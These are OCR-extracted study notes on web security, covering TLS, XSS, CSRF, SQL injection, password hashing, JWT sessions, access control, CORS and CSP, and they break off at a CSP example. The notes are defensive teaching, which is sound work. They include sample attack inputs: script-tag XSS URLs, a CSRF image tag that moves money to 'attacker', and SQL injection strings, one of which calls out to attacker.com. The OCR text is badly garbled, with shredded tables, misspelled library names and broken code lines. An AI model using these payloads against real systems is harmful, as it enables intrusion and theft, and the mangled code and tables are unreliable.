---
title: Web Development Security — Merged
topic: web-security
note_kind: study-notes
source_type: my-notes
source_file: studynotes/web-security-notes-merged.md
---

# Web Development Security — Merged

# Part 1 — Web development security concepts

<!-- page 1 -->
ao &

02
03
04
05

06

 

08
09

A
Y
a
4)
07 {Op
OD
AN

a =

Identify
Threats

From Basics t

 

Authentication

& Sessions

Authorization

& Access Control
CORS &

Browser Security

Security Headers

& CSP

API Security
& Rate Limiting

File Upload
& Path Traversal

Secrets &

Environment Variable Security

Dependency &
Deployment Security

OWASP Top 10
& Real-World Attacks

 

Prevent Follow
Attacks Best Practices

o Real-World Examples

    

  

 

 

 

 

 

 

 

 

 

— Vv) =
Client Secure Server

Web App

~ | Reol-W orld Examples

nerabilities

—

Common \lul

Code Examples

7
cc ib Checklist
= EA — mill ae" Questions

wm Interview
wi Practical

Scenarios

Build
Secure Apps

<!-- page 2 -->
1. Web Security Fundamentals

What _is Web Security?
Web security is the practice of protecting websites, web applications, APIs,

users, and data from unauthorized access, misuse, and attacks. It ensures

the confidentiality, integrity, and availability of web systems.

 

 

 

 

 

 

CIA Triad
Component Description
Confidentiality Only authorized people can access the data.
Integrity Data remains accurate and unaltered.
Availability Systems and data remain accessible when needed.

 

 

Attack Surface
Attack surface refers to all the points where an attacker might try to enter,

interact with, or extract data from a system.
Examples :

— Login forms (username and password)

— APIs (endpoints and requests)

— File uploads (malicious files)

— Cookies and sessions (session hijacking)

— Third-party dependencies (vulnerable libraries)

— Server configuration (misconfigurations)

Authentication vs Authorization

 

 

 

 

Authentication Authorization
Answers : Who are you? Answers : What can you do?
Verifies the identity of a user Determines the permissions of a user

 

Examples : Passwords, MFA, Passkeys Examples : Roles, Permissions, Access Policies

 

 

 

Happens during login Happens after authentication

 

 

Common Threats

— XSS (Cross-Site Scripting) — Inject malicious scripts

— CSRF (Cross-Site Request Forgery) - Perform unwanted actions
— SQL Injection - Manipulate database queries

— Broken Access Control - Access unauthorized resources

— Credential Theft - Steal passwords or tokens

— Insecure Dependencies —- Vulnerable third-party libraries

Security Principles

— Least privilege - Give only required access.

— Defense in depth - Use multiple layers of security,

— Secure defaults - Use secure configuration by default.

— Input validation - Validate and sanitize user inputs.

— Keep software updated - Apply security patches regularly.

- Log and monitor - Track and alert suspicious activity.

 

 

 

Web Application Flow (Security Perspective)
Web App

User 5 HTTPS ) )
[ (Browser) he pS (Server) |
}———————. Protect every layer. ———————_}
— ee

API / Database
(Backend)

<!-- page 3 -->
2. HTTPS, TLS + Secure Communication

 

 

What is HTTPS ?

HTTPS (Hyper Text Transfer Protocol Secure) is the secure version of HTTP. It uses
TLS (Transport Layer Security) to encrypt the communication between the client (browser)

and server, ensuring data confidentiality, integrity and authentication.

Why HTTPS is Important ?

 

— Protects sensitive data (passwords, tokens, payment details)

>

ed
ad
—

Prevents eavesdropping and man-in-the-middle attacks
Ensures data integrity (not modified during transit)
Authenticates the server using digital certificates

Builds trust with users and required for modern web features (e.g. cookies with Secure flag)

 

 

 

 

 

 

What is TLS? e TLS vs SSL
TLS (Transport Layer Security) is a Feature TLS SSL
cryptographic protocol that provides Full form Transport Layer Security Secure Sockets Layer
secure communication over a network. Current status | Actively used (TLS 12, 13)| Deprecated
It encrypts the data, verifies the identity Security More secure Less secure
of the server using digital certificates Performance | Better performance lower
and ensures data integrity. (TLS 1.3)
Usage Modern web applications | Old and obsolete

 

 

 

 

TLS Handshake (Simplified - TLS 1.3)

 

 

Client Server
(Browser) (Website)
@) Client Hello (supported TLS version, cipher suites, random data)

| e Digital Certificates

Steps Explained :
1 Client sends supported TLS

2 Server responds with its certificate

 

and selected cipher suite.

|
versions and random data.
|
|
3 Client verifies the certificate with |

 

Q) Server Hello (selected cipher suite, certificate, random data) _
8) Verify certificate (client checks CA, donate expiry, signature)

a trusted Certificate Authority (CA). |

4 Both generate a shared session key

 

@ Key Exchange (both generate shared secret)

using asymmetric encryption.
gaesy JP

 

> 5 Further communication is encrypted |
|

using symmetric encryption (AES). |

1
|
!
1
|
|
!
!
a 1
if |
|
‘
‘
|
|
|
|
1
|
(
1
‘
\

 

©) Encrypted Communication (using symmetric encryption)

A digital certificate is issued by a trusted
Certificate Authority (CA) and is used to verify
the identity of a website. It contains :

>
> ‘ 4

@ How Encryption Works?

Asymmetric Encryption (during handshaske)
e Uses a pair of keys (public and private)

e Used to securely exchange the symmetric key

 

 

 

Common Name (CN)

Domain name (e.g. example.com)

e Example : RSA, ECC

 

 

Symmetric Encryption (for data transfer)

 

 

 

 

 

 

 

 

 

e Uses the same key for encryption and decryption
e Faster and used for actual data communication

e Example : AES (Advanced Encryption Standard)

 

e HSTS (HTTP Strict Transport Security)

 

 

 

HSTS is a security mechanism that forces browsers

 

to always use HTTPS for a domain, even if the user
types HTTP. It helps prevent downgrade attacks.

 

 

 

Example Response Header :
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload

 

 

 

 

 

 

 

 

Issuer Certificate Authority (e.g. Let's Encrypt)
Validity Period Start and expiry date
Public Key Used for encryption
Digital Signature Signed by CA (verifies authenticity)
HTTP vs HTTPS
Feature HTTP HTTPS
Protocol HTTP HTTP over TLS
Security Not secure Encrypted and secure
Port 80 443
Data Plain text Encrypted (cipher text)
Use case | Not recommended | Recommended for all websites

Directives :
@ max-age : Time (in seconds) to remember HTTPS (e.g. 1 year)

 

 

}

 includeSubDomains : Applies to all subdomains
© preload : Allows inclusion in browser preload list

)

o- Page 2 ——e

<!-- page 4 -->
~.

 

3. Cross-Site Scripting (XSS)

“What is XSS?

 

 

 

 

 

Impact of XSS
Cross-Site Scripting (XSS) is a web security vulnerability Steal cookies and session tokens
that allows an attacker to inject malicious scripts (usually ° Impersonate users
PiawnSchigh) ieta phate. ileke coche mln the vite e Perform unauthorized actions
PETA) Eg) ie Ned en a HN , EU ¢ Redirect to malicious sites
browser and can steal sensitive data, hijack sessions, or fe iDetates webcibes
‘perform actions on behalf of the user. © Phishing attacks
Types _of XSS
Type Description Where it happens Example Persistence

 

| Reflected XSS

Malicious script is reflected
off the server and returned

URL parameters, https: //example. com/search?

Non-persistent
(Requires user to

 

 

direct!

 

in the browser

manipulating the DOM.

 

(using DOM APIs) innerHTML = location. hash

 

 

in the response. search forms, etc. q=<script>alert(1)</script> click link)
} Malicious script is stored : 5 Persistent
Stored XSS | on the server (e.g. in database) ance Sn posts, Sh cank: )</script> (Affects all users
| and served to users. eee Weer sth: who view the content)
DOM-based XSS Malicious script is executed Client-side JavaScript | document..getElementByld('msq’).| Non-persistent

(Executed in browser)

 

1. Reflected XSS Example

e 2. Stored XSS_ Example

 

| Vulnerable Code (Node. js + Express)

Vulnerable Code (Comment System)

 

const query = req.query.q;

 

app.get('/search’, (req, res) => {

res.send("<h2>Search results for: ${query}</h2>");

app.post('/comment', (req, res) => {

const comment = req.body.comment;

 

 

_ Attack URL:
» https: //example. com/search?q=<script>alert(’XSS')</script>

» Output in Browser:

Search results for: XSS

3. DOM-based_XSS_Example

res.send("Comment added");
);

 

// Directly saving user input to database
db. query(" INSERT INTO comments (text) VALUES (?)", [comment]);

 

 

Malicious Input:
<script>alert('Stored XSS')</script>

When any user views the comments page:
]

 

Comments |

User1: Nice post!
User2: <srip>ale ‘Stored 18))</si>

 

 

Vulnerable Code (Client-side JavaScript)

 

<script>

</script>
<div id="message"></div>

 

const hash = location. hash. substring(1);
document. getElementByld('message’).innerHTML = hash;

Attack URL:

https: //example. com/’ page# <script>
alert('DOM XSS')</script>

 

 

Love to Prevent XSS ?

>

Stored XSS

4

Output in Browser:

DOM XSS

[oe ]

 

 

Method

Description

 

Input Validation and Sanitization

Validate and sanitize all user inputs. Remove or escape HTML and JavaScript code.

 

Output Encoding

Encode output based on contest (HTML, JavaScript, URL, CSS).

 

Use Frameworks with Auto-Escaping

Use secure frameworks like React, Angular, Vue which automatically escape output.

 

i} HttpOnly and Secure Cookies

Content Security Policy (CSP)

Restrict execution of inline scripts using CSP headers.

 

Prevent cookie access through JavaScript.

 

Avoid innerHTML

Use textContent or safe DOM methods instead of innerHTML.

 

Use Security Libraries

Use libraries like DOMPurify to sanitize HTML content.

 

Set X-XSS-Protection Header

 

 

Enable browser's XSS_ filtering (deprecated in modern browsers, use CSP instead).

 

 

e Never trust user input.

© Always validate, sanitize and encode data.

Key Takeaways

e Use modern frameworks and security headers.
© Follow the principle of least privilege.

ne

i — Page a e

codedsoul_05

<!-- page 5 -->
| What is CSRF? /
_ Cross-Site Request Forgery (CSRF) is a web security attack where an attacker

' website. The attacker leverages the user's existing session (cookies) to perform
, authorized actions without the user's knowledge.

 

4. Cross-Site Request Forgery (CSRF)

 

 

i CSRF attacks

| exploit the trust
tricks a logged-in user’s browser into making an unwanted request to a trusted | between the user's

| browser and a

i trusted. website.

’ How CSRF Works ? (Attack Flow)

 

i { Result :
O Attacker’s Browser automatically Trusted Website '
ie Malicious Website ?| sends request with  |—? (e.g. bank.com) —>} Unwanted action
\

 

 

 

Tr is performed
(Logged in)

stored cookies
User visits a malicious (e.g. session cookie) Processes the request

link or website

 

(e.g. money transfer,
thinking it's from a change email, etc.)

legitimate user. 92832) ~----=--~----~-

MS A ee

' Example of CSRF Attack

 

1. User is logged in to bank.com || 2. User visits malicious website (attacker.com) 3. Browser sends request automatically

 

_ CSRF vs XSS (Difference)

| Types of CSRF Attacks

Type Description Example
Basic CSRF Tricks user to perform a state-changing action Transfer funds, change password
| | Login CSRF | Forces user to login to attacker’s account Victim unknowingly logs into attacker's account |
CSRF via GET Uses GET request for state-changing action https: //bank.com/ delete ?id=1
| CSRF via POST Uses auto-submitted form or img tag Auto-submitting form to change email

| How to Prevent CSRF ?

Browser includes session cookie

with the request:

GET /transfer?to=attacker&amount=10000
Cookie: sessionid=abc123

Browser stores session cookie: Malicious page contains:

Cookie: sessionid=abc123

 

 

<img src="https: //bank.com/transfer?
to=attacker&amount=10000" />

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

Feature CSRF XSS
Goal Perform unwanted actions using user's session Inject and execute malicious scripts
How it works Tricks browser to send a request Injects JavaScript into the page ll
Requires user interaction | Yes (visit malicious link/site) Sometimes (depends on type)
Affects State-changing requests (POST, PUT, DELETE) Can steal data, cookies, session tokens
Example Transfer money, change email Steal cookies, redirect to malicious site

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

Method Description Example / Implementation
CSRF Tokens Use a unique, unpredcitable token for each request Include token in form and validate on server
SameSite Cookies Restrict cookies from being sent in cross-site requests | Set cookie with SameSite=Lax or SameSite=Strict
Check Origin / Referer | Validate the request origin or referer header Reject requests from unknown origins
Use POST instead of GET | Avoid state-changing actions via GET Perform sensitive actions using POST
Re-authentication Ask for password or OTP for critical actions Before changing email or transferring money
_ Example: CSRF Token Implementation e SameSite Cookies
HTML Form (with CSRF token) Backend Validation (Node.js - Express) SameSite is a cookie attribute that

 

<form action="/transfer” method="POST"> app.post("/transfer’, (req, res) => { prevents cookies from being sent

 

 

 

 

 

<input type="hidden" name="csrf_token" const token = req.body.csrf_token; in cross-site requests.
value="random_token_123" /> if (token !== req. session.csrf_token) { e A j
<idpth; typibsltesth nate Marntal- he ; relurn res.status(403) send( "Invalid CSRF token’); | | Set-Cookie Examples :
<button type="submit">Transfer</ button> HP Draceed walt tronter Set-Cookie: sessionid=abc123; SameSite=Lax
</form> }): Set-Cookie: sessionid=abc123; SameSite=Strict

 

 

 

 

Key Takeaways

© CSRF exploits the trust between browser and website. e Validate the origin and use POST for sensitive actions.
@ Use CSRF tokens and SameSite cookies to prevent it. e Always verify and protect state-changing requests.

igh as

<!-- page 6 -->
9. SQL Injection + Database Security

 

 

|!

@ What is SQL Injection ?
| SQL Injection (SQLi) is a web security vulnerability that
allows an attacker to manipulate a database by injecting
| malicious SQL code into input fields. It happens when
' user input is directly used in SQL queries without proper

+ validation or sanitization.

How SQL Injection Works ? (Basic Flow)

 

 

 

“Impact of SQL Injection

Read sensitive data (users, passwords)
Modify or delete data

Bypass authentication (login without password)
Steal entire database

Execute administrative operations

Gain server access in some cases

bots ee a SE SS SS en

 

ee rs

Example of Malicious Input

 

   
   

User Input
(Malicious SQL)

 
 
     

 

Vulnerable
Web Application
(concatenates input)

   

SQL Query
modified by attacker

e Types of SQL Injection

Database

(executes malicious

Input (username):
"OR '1'="1

1
!
\
|
|
Resulting Query: |

    
   
   

{
|
|
'
query)
| [ SELECT * FROM users
| | WHERE username = " OR '1'="1'
\ AND password = "';

SEE

 

 

 

Type Description Example Impact
In-band SQLi Attacker gets data in " UNION SELECT ... -- Read data
same response
Error-based SQLi Uses database error ‘ AND 1=CAST(‘a’ AS INT) -- Extract data from
messages error messages

 

Boolean-based Blind SQLi

Uses true/false conditions " AND 4=1 --

 

Time-based Blind SQLi

Uses time delay to infer date

'; WAITFOR DELAY '0:0:5' --

Infer data using

response time

 

Out-of-band SQLi

 

 

(e.g. DNS, HTTP)

Uses external channel

" UNION SELECT
LOAD_FILE(‘http://attacker.com’) --

 

Extract data via

external channel

 

 

e Vulnerable Code Example

e Secure Code Example (Parameterized Queries)

 

 

 

a

automatically escapes the
input, preventing

 

 

 

'
| The database driver |
|
!
t
\

|
t
injection attacks. |

 

 

 

 

 

 

 

e Automatically uses parameterized queries

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

Node. js + Express (Vulnerable) Node. js + Express (Using Parameters)
app.get('/user’, (req, res) => { app.get('/user', (req, res) => {
const username = req.query.username; const username = req. query. username;
const query = "SELECT * FROM users const query = "SELECT * FROM users
WHERE username = ™ + username = """; WHERE username = ?”;
db.query(query, (err, result) => { db.query(query, [username], (err, result) => {
res. json(result) ; res. json(result) ;
; });
»: 1):
e  Using_ORM (e.g. Sequelize, Prisma) aa
\
Sequelize Example (Safe by Default) Prisma Example (Safe by Default) jae wet a
const user = await User. findOne({ const user = await prisma.user.findUnique({] ! ¢ Handles input escaping
where: { username: req.query.username } where: { username: req.query.username }
iL): |}:
e@ Other Database Security Practices :
Practice Description |
Tnput Validation Validate and sanitize all user inputs | 0
Parameterized Queries Use prepared statements (no string concatenation) | OO Use ORM frameworks
Use ORM Leverage ORM frameworks (e.g. Sequelize, Prisma, Hibernate) | | O Validate and sanitize user inputs
Least Privilege Use database accounts with minimal permissions | O
Disable Dangerous Features | Disable multi-statements and risky functions 'O
+ | Use Stored Procedures | Use parameterized stored procedures 0
| Keep Software Updated | Update DBMS and drivers reqularly ey
Monitor and Log Log suspicious queries and monitor database activity | 0
Encrypt Sensitive Data | Encrypt sensitive data at rest and in transit ; O) Enable logging and monitoring
{ i}
e Key Takeaways

| @ Never trust user input.
@ Use parameterized queries or ORM.

@ Follow least privilege principle.

e —— Page 5 ——e

e Keep database and libraries updated.
@ Validate and sanitize inputs.
@ Monitor and log suspicious activity.

|
| @ Reduces risk of SQL injection
| @ Provides higher-level abstractions

SQL Injection Prevention Checklist
Use parameterized queries or prepared statements

Use least privilege database accounts
Disable unnecessary database features

Implement proper error handling (avoid showing DB errors)
Use stored procedures with parameters
Keep database and libraries updated

Use Web Application Firewall (WAF)

<!-- page 7 -->
6. Authentication + Password Security

 

 

i ——_ 6.
What is Authentication ?
Authentication is the process of verifying the identity

| of a user. It answers the question “Who are you?”

+ It usually involves a username/password, OTP, biometric

| data, or third-party login (Google, GitHub, etc).

| How Authentication Works ? (Basic Flow)

Server validates
| L credentials

 

 

 

User
enters credentials

 

|
}
Password Hashing
{

hash) which cannot be reversed.
| original password cannot be retrieved.

|
| Popular Hashing Algorithms

>

Password hashing converts a plain password into a fixed-length string
( ven if the database is leaked, the

e What is Password Security ?

Password security refers to the techniques used to
store and manage passwords safely. ‘asswords
should never be stored in plain text. Instead, they
should be hashed using secure algorithms like berypt
or Argon2.

Tf valid,
create a session or
generate a token

User gets access
to protected

resources

(JWT)

 

|

|

| e Prevents password leakage

| e@ Cannot be easily reversed

|e Slows down’ brute force attacks

| @ Each password gets a unique salt

' e Recommended algorithms: berypt, Argon2, serypt

op a a em can a pa opens a SRY

 

 

 

 

 

 

 

 

 

 

 

Example: Hashing Password with berypt (Node. js)

 

[Algorithm Description Key Features Recommended
MDS Old ond insecure __ Nery fost, easily cracked = No X_
SHA-1 Old and insecure Fast, vulnerable to attacks No X
berypt Widely used and secure Slow, includes salt, adjustable cost Yes
Argon2 Modern and more secure Best. security, memory-hard, resistant to GPU attacks Yes

scrypt Secure alternative Memory-hard, good protection Yes

e Example: Hashing Password with Argon2 (Node. js)

 

 

| // Hashing password

const saltRounds = 12;
| const hashedPassword = await berypt.hash( 'myPassword 123’, saltRounds);
console. log(hashedPassword);

| // Comparing password during login
const isMatch = await berypt.compare('myPassword123°, hashedPassword);
| | console log(isMatch); // true or false

|
const berypt = require( ‘berypt' );
|

 

const argon2 = require('argon2');

// Hashing password

const hashedPassword = await argon2. hash( ‘myPassword123');
console. log( hashedPassword);

// Nerifying password
const isMatch = await argon2. verify(hashedPassword, ‘myPassword123’);
console.log(isMatch); // true or false

 

 

 

“Multi-Factor Authentication (MFA)
MFA

 

adds an extra layer of security by requiring two or more

verification methods.

{
| [Common MFA Methods

| ° Something you know (password)
:

|

 

 

@ Something you have (mobile device, authenticator app)
Something you are (biometric - fingerprint, face ID)

 

 

 

Other Login Protection Techniques

e MFA Flow Example (TOTP

 

User enters |__, Server verifies cele fas Access granted
password password Authenticliarh if both are valid

 

 

Popular MFA Tools
e oe Authenticator (TOTP)

(
'
|
I
| @ Autl
|
I
\.

‘

e@ SMS OTP (less secure)
© Hardware keys (e.g. YubiKey)

 

 

 

 

| Technique Description Implementation Tips

Rate Limiting Prevent multiple login attempts Limit requests per IP (e.g. 5 attempts in 15 minutes)
1 | Account Lockout Temporarily block account after failed attempts | Lock for 15 to 30 minutes
| | CAPTCHA Prevent automated login attempts Use Google reCAPTCHA

 

Strong Password Policy Force users to set strong passwords

Minimum 8 to 12 characters, include numbers and symbols

 

Session Management

Secure session tokens and invalidate on logout

Use HttpOnly cookies, secure flag

 

Device and Location Tracking | Detect unusual login activity

Send alert email for new device or location

 

 

 

 

 

 

, | Use HTTPS Encrypt data during transmission Always use HTTPS to protect credentials
Key Takeaways
© Never store passwords in plain text. © Always use HTTPS. a odedsoul_05
© Use strong hashing algorithms like berypt or Argon2 © Follow the principle of least privilege.
{ © Implement MFA for important accounts. © Monitor suspicious login activity.
e © Keep authentication libraries and dependencies updated.

Use rate limiting and account lockout.

°— Page

we

6 —e

<!-- page 8 -->
7. Session Management + JWT Security

 

 

What is Session Management ?

 

Session er is the process of ees a

_user’s state (logged in or not
| It helps the server identify and keep track of a user
| using a session ID or a token (like JWT).

|

) across multiple requests.

Why it is Important ?

Keeps users logged in across multiple pages
Maintains user- specific data and preferences
Prevents unauthorized access

Helps in secure authentication and authorization

How Traditional Session Management Works ? (Server-side Sessions)

 

 

User logs in

(with cre sa) H,

Server verifies
and creates a session

stores in server memory / DB)

Server sends a
session ID (in cookie)

B { Browser sends Server validates
: Bea) session ID in every session ID and
bate re L request gives access

 

Session Storage Options

 

{Session ID in Cookie }

 

|
| Set-Cookie: sessionld=abc123;

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

Storage Description Use Case Pros Cons
3 HttpOnly; Secure; SameSite=Strict
Tn-memory Stores session data Small Fatt Lost hart be so NS OB Par ae = Se ee
(eg. Me arse) alien apps ‘as ost on server res a some
Database Chaeetresuontdila Fen NERS ae ‘Important Cookie Attributes
(e.g, MongoDB, Retis) | in database ES | ae Oe ey | © HttpOnly = Not accessible via JS
f - 2 ; ; e Secure : Sent only over HTTPS
Beit is By by a oe cal ie Fase on pecan ees le | @ SameSite : Prevents CSRF attacks
File-based Stores seston data | Small apps | Single Not scalable | © Expires : Sets cookie expiry time
eee © Domain/Path: Controls where cookie is sent |
What is JWT ? What is JWT ? (JWT vs Session = tst—<—S~™S '
| JWT (JSON Web Token) is a compact, URL-safe token used for authentication | Feature Session JWT
and doe Tt contains user information in a signed format. | | Storage | Server-side Client-side
| + Data stored | Session ID User data (claims)
ti | | Example
| "DWT Structure NT tat decoded | Scalability | Harder Easier (stateless)
| Fett “108 || Seerity | More secre | Needs proper handing |
A | | | nee ae ae ane ee | Size Small (ID) Larger (contains data)
Header Payload Signature vexpt: re 45 678, Use case Traditional web apps | Modern web apps
| | (encoded JSON) (encoded JSON) (verified using secret key) || "iat". 4742342078 | and APIs
eS a IR rT OE J } Ns ciashshstoastaiesenestennhiemntesiiaiiaasesitseskiesasenatabains accesses phniadinainnsiasenbieaisiaias tae? J
Types of Tokens (JWT, ) e Example: Generate and Verify JWT (Node. js - Express) |
Token Type Purpose Lifetime Generate JWT (Login) Verify JWT (Middleware)
Access Token Used to access protected resources | Short (5-15 mins) const jwt = require(’jsomoktoiken’); const jt = require(jsormoktokem'); |

| (APIs)

const token = jwt-sign(

function authenticate(reg, res, next) {

 

Refresh Token

Used to get a new access token
when it expires

Long (days/ weeks)

 

 

 

 

ID Token Contains user identity info Short
(used in OAuth / OpenID)
Token Type (Bearer) | Sent in Authorization header Used with access token

 

 

 

How Refresh

Token Flow Works ?

 

 
   

  
   
 

User in

(enters credentials)

 

{ userId: user.id, email: user.email },
process. env. JWT_SECRET,
{ expiresIn: ‘15m’ }

);

res.json({ token });

const token = req.headers. authorization | }
2. split(’ N03), |

const decoded = jwt.veri Eiltcten,
process. env. JWT_SECRET);
req.user = decoded;
next();
} catch (err) {
res. status(401).json({ message: ‘Invalid ||
token’ }); |

 

 

 

Server sends

Access Token

(short-lived)
+

Refresh Token
(long-lived)

 

 

“How to Handle Logout ?

@ Client deletes

tokens (cookies or localStorage)

Access Token
for API requests

   
   
   

 
    
  

Client uses
expires,

~@ Ibalidate refresh token on server (delete from DB or blacklist)
® Clear session data (if using server-side sessions)

@® Redirect to login page
Key Takeaways

Sessions store data on server, JWT stores data in token
Use secure cookies and https

Always validate and protect tokens

°
e
@ Use short-lived access tokens and refresh tokens
e
e

Implement proper logout and token invalidation

° — Page

When Access Token

Refresh Token to get
a new Access Token

 
   
  

User stays logged. in
without. entering
credentials again

client sends

Best Practices

Use HttpOnly and Secure cookies for session tokens

Use short-lived access tokens and long-lived refresh tokens
Implement token refresh with rotation (issue new refresh token)
Store sensitive tokens in cookies (not in localStorage)

Tnvalidate tokens on |

Use HTTPS for all communication

Implement rate limiting and login attempt protection

| 05

J ~—e

<!-- page 9 -->
8. Authorization + Access Control

 

 

What is Authorization ?

Authorization is the process of deciding what resources
a user can access and what actions they can perform

after they are authenticated. It answers the question

“What are you allowed to do?”.

e What is Access Control ?

Access control is a set of policies and mechanisms
used to enforce authorization. It ensures that users
can access only the resources and actions they are

permitted. to.

e Authentication

vs Authorization

 

Access Control Flow

 

 

 

   

 

 

 

 

 

  

Feature Authentication Authorization
| |. Purpose Verifies identity (Who are you?) Determines permissions (What can you do?)
Happens when During login After authentication Check Authorization
Example Login with email and password Accessing an admin dashboard (Policies / Rules)
“Common methods | Password, OTP, OAuth, JWT | RBAC, ABAC, ACL, Policies =

 

 

e _ Types of Access Control

 

Allow or Deny Access
to Resource

paesessosanseaeeenessse==
t
1
1
'
|

   

 

Type

Description

Example

Use Case

 

RBAC
(Role-Based Access

Permissions are assigned

Control) | based on user roles.

Admin, Editor, Viewer

Most common in web apps

 

ABAC

(Attribute-Based Access Control)

Permissions are based on
user attributes, resource
attributes and environment.

user.department = “sales”
and resource.type = “report”

Fine-grained and dynamic
access control

 

ACL
DAC

 

| (Access Control List)

(Discretionary Access Control)

Permissions are defined
per resource.

Resource owner decides
who can access.

 

File readable by user A, B

 

(gent shares ‘fle withwansthersuseril

File systems, cloud storage

| Personal files, drama! sharing

 

 

 

e  Role-Based Access Control (RBAC)

 

—

permissions.

Admin
Editor

Viewer

Users are assigned to roles and each role has specific

-—>

+ Create,

Read, Update

 

Create, Read, Update, Delete

e Attribute-Based Access Control (ABAC)

 

Access is decided based on attributes like user attributes,

resource attributes, environment and policies.

if (user.department == “sales” &&

 

ooo0000000

—

1

te

I 5 Read only

Insecure Direct Object Reference (IDOR)

IDOR occurs when a user can access resources directly

by modifying the ID in the URL or request without proper

 

|
allow();
|
|
|

 

resource.type == “report” && User attributes
request.time < "6PM") { (role, department, location) |
Resource attributes |
} else { (type, owner, sensitivity) |
deny(); Environment attributes |
} (time, IP address, device) |

rs

e Privilege Escalation

Privilege escalation happens when a user gains higher

privileges than intended.

 

authorization checks.
{ Vulnerable E | Secure Example

GET /api/users/123/profile

1

|

| If user changes 123 to 124,

| they can access another user's data.

'req.user.isAdmin) {

// return user data
});
Best_Practices
Always validate permissions on the server side
Use RBAC or ABAC as per use case
Never trust user input (especially IDs)

Implement proper authorization checks in APIs

Use least privilege principle (give minimum required access )
Validate roles and permissions in every request

Use secure session management and JWT validation

Log and monitor unauthorized access attempts

Regularly review and audit access controls

Key Takeaways

© Authentication verifies identity, authorization decides access.

@ Use RBAC for simple role-based access and ABAC for complex, dynamic access.
e Always validate permissions and prevent IDOR and privilege escalation.

app.get(‘/api/users/:id’, (req, res) => {
if (req.user.id !== req.params.id &&

|
|
| return res.status(403).send( ‘Forbidden’ );
|
|

e Example: Middleware for RBAC (Node.js + Express)

e@ Normal user accessing admin endpoints
Exploiting misconfigured roles

Modifying JWT to get admin role
Bypassing access control in APIs
Using vulnerable third-party libraries

 

 

const checkRole = (allowedRoles) => {
return (req, res, next) => {
if (SallowedRoles. includes(req.user.role)) {
return res. status(403).json({ message: ‘Access Denied’ });

next();
}s

Ys
app.get(‘/admin’, authenticate, checkRole(["admin']), (req, res) => {
res.send(‘Admin Dashboard’ );

 

 

e@ Follow the principle of least privilege.
@ Audit and monitor access regularly.

@ Implement secure and consistent access control policies.

° — Page 8 —e

<!-- page 10 -->
4. CORS + Browser Security

 

 

 

— e —
What is Same-Origin Policy ? @ “What is an Origin ? 1. teil )
Same-origin policy (SOP) is a browser security mechanism An origin is defined by three things:

Protocol (http or https)
Domain (example.com
Port (80, 443, 3000, etc.)

If any one of these is different, the origin is different.
[ Origin = Protocol + Domain + Port ]

that restricts a web page from making requests to a
different origin (domain, protocol or port). It prevents
malicious websites from accessing sensitive data from
other websites.

 

 

 

 

 

Example of Same-Origin Policy

 

   
  
   

 

   

 

 

 

 

 

 

 

URL 1 URL 2 Same Origin ?
Not allowed https://example.com https://example.com Yes
Frontend by default Backend https://example.com http://example.com No
https://example.com —x— https: //api.example.com eT hiss Tan ; eee we
(Different. orign) ps://example.com tps://api.example.com Ce
https://example.com:3000 | _https://example.com No
What is CORS ? Cs

CORS (Cross-Origin Resource Sharing) is a mechanism
that allows a server to specify which origins are allowed
to access its resources from a different origin. using

HTTP. headers.

~ How CORS Works ?

  
     

Sends request with Responds with

      

 

 

 

 

 

 

 

 

 

 

 

 

  
    

https:// le. https://api. le. me respulise Ls OGDeSS
ee ae so If not > blocked by browser
CORS Request Types
Type Description When used ? Example
Simple Request Basic requests that do not GET, POST, HEAD with simple headers ee a eres)
need. preflight. (Content-Type: text/plain, application/json, form-data) | (method: ‘GET’
; Browser first sends an OPTIONS | Non-simple methods (PUT, DELETE), OPTIONS /api/data
Preflight, Request request to check permissions. Pe ae (Authorization, etc.) Origin: https://example.com
Access-Control-Request-Method: PUT
Preflight Request Flow
1. Browser sends >| 2: Server responds >| 3. Browser sends >| 4. Server responds
OPTIONS request with CORS headers actual request with data
(Preflight
OPTIONS /api/data HTTP/1.1 ye . oO ORGe PUT /api/data HTTP/1.1 HTTP/1.1 200 OK
Origin: https://example.com Si are ae ig AR Origin: https://example.com Access-Control-Allow-Origin:

https: //example.com Sarit at aia 2
Access-Control-Request-Method: PUT || A cess-Control-Allow-Methods: Conte cppllenl olson

Authorization: Bearer token

https: //example.com
Content-Type: application/ json

 

Access-Control-Request-Headers: GET. POST. PUT. DELETE
Content-Type, Authorization y i :

Access-Control-Allow-Headers: " noe
Content-Type, Authorization { “success”: true}
Access-Control-Max-Age: 600

 

 

 

 

 

 

 

 

 

 

 

 

 

 

 

Important CORS Headers e@ Example: Enable CORS in Express (Node. js)
Header Description const express = require(‘ express’);
Access-Control-Allow-Origin Specifies which origins are allowed const cors = require( ‘cors’);
Access-Control-Allow-Methods | Allowed HTTP methods (GET, POST, etc.) const app = express();
Access-Control -Allow-Headers Allowed custom headers app.use(cors({
Access-Control-Allow-Credentials | Allows cookies/credentials to be sent oe het oan DELETE")

: Shae aes : methods: : . : :
cera LN a ig (in ecg) ae aire espe allowedHeaders: [‘Content-Type’, ‘Authorization’ ],
Access-Control-Expose-Headers | Headers exposed to browser (not just simple ones) credentials: trite

}));
Best Practices e Key Takeaways
OO Allow only trusted origins (avoid '*’ in production) © Same-origin policy protects users from malicious websites.
0) Use specific HTTP methods and headers © CORS allows controlled access to resources from different origins.
O Enable credentials only if required © Preflight requests are sent for non-simple requests.
0 Set a proper Access-Control-Max-Age @ Use proper CORS headers and allow only trusted origins.
O Validate and sanitize inputs on server side © ORS is a browser-enforced security mechanism, not a server-side one.

‘Sage Js

<!-- page 11 -->
10. Content Security Policy + Security Headers

 

 

 

Se
e | What is Content Security Policy (CSP) ? © Why is CSP Important ?
Content Security Policy (CSP) is a security mechanism e@ Reduces the impact of XSS attacks
that helps prevent attacks like Cross-Site Scripting (XSS) e@ Prevents loading of malicious scripts
which sources of content (scripts, styles, e

by spect

images, etc.

@ How CSP Works ?

are allowed to be loaded on a web page.

Controls where resources (scripts, styles, images) can

be loaded from

e Helps create a safer and more trusted website

 

 

   
   

 

 

 

 

CSP Example Polic

 

 

 

 

 

 

 

 

 

 

 

 

 

 

B a > Content-Security-Policy:
CSP te Checks each resource Allows or blocks default-src ‘self’:
ee (scripts, styles, images, etc.) resource based script-src ‘self’ https://cdn.example.com;
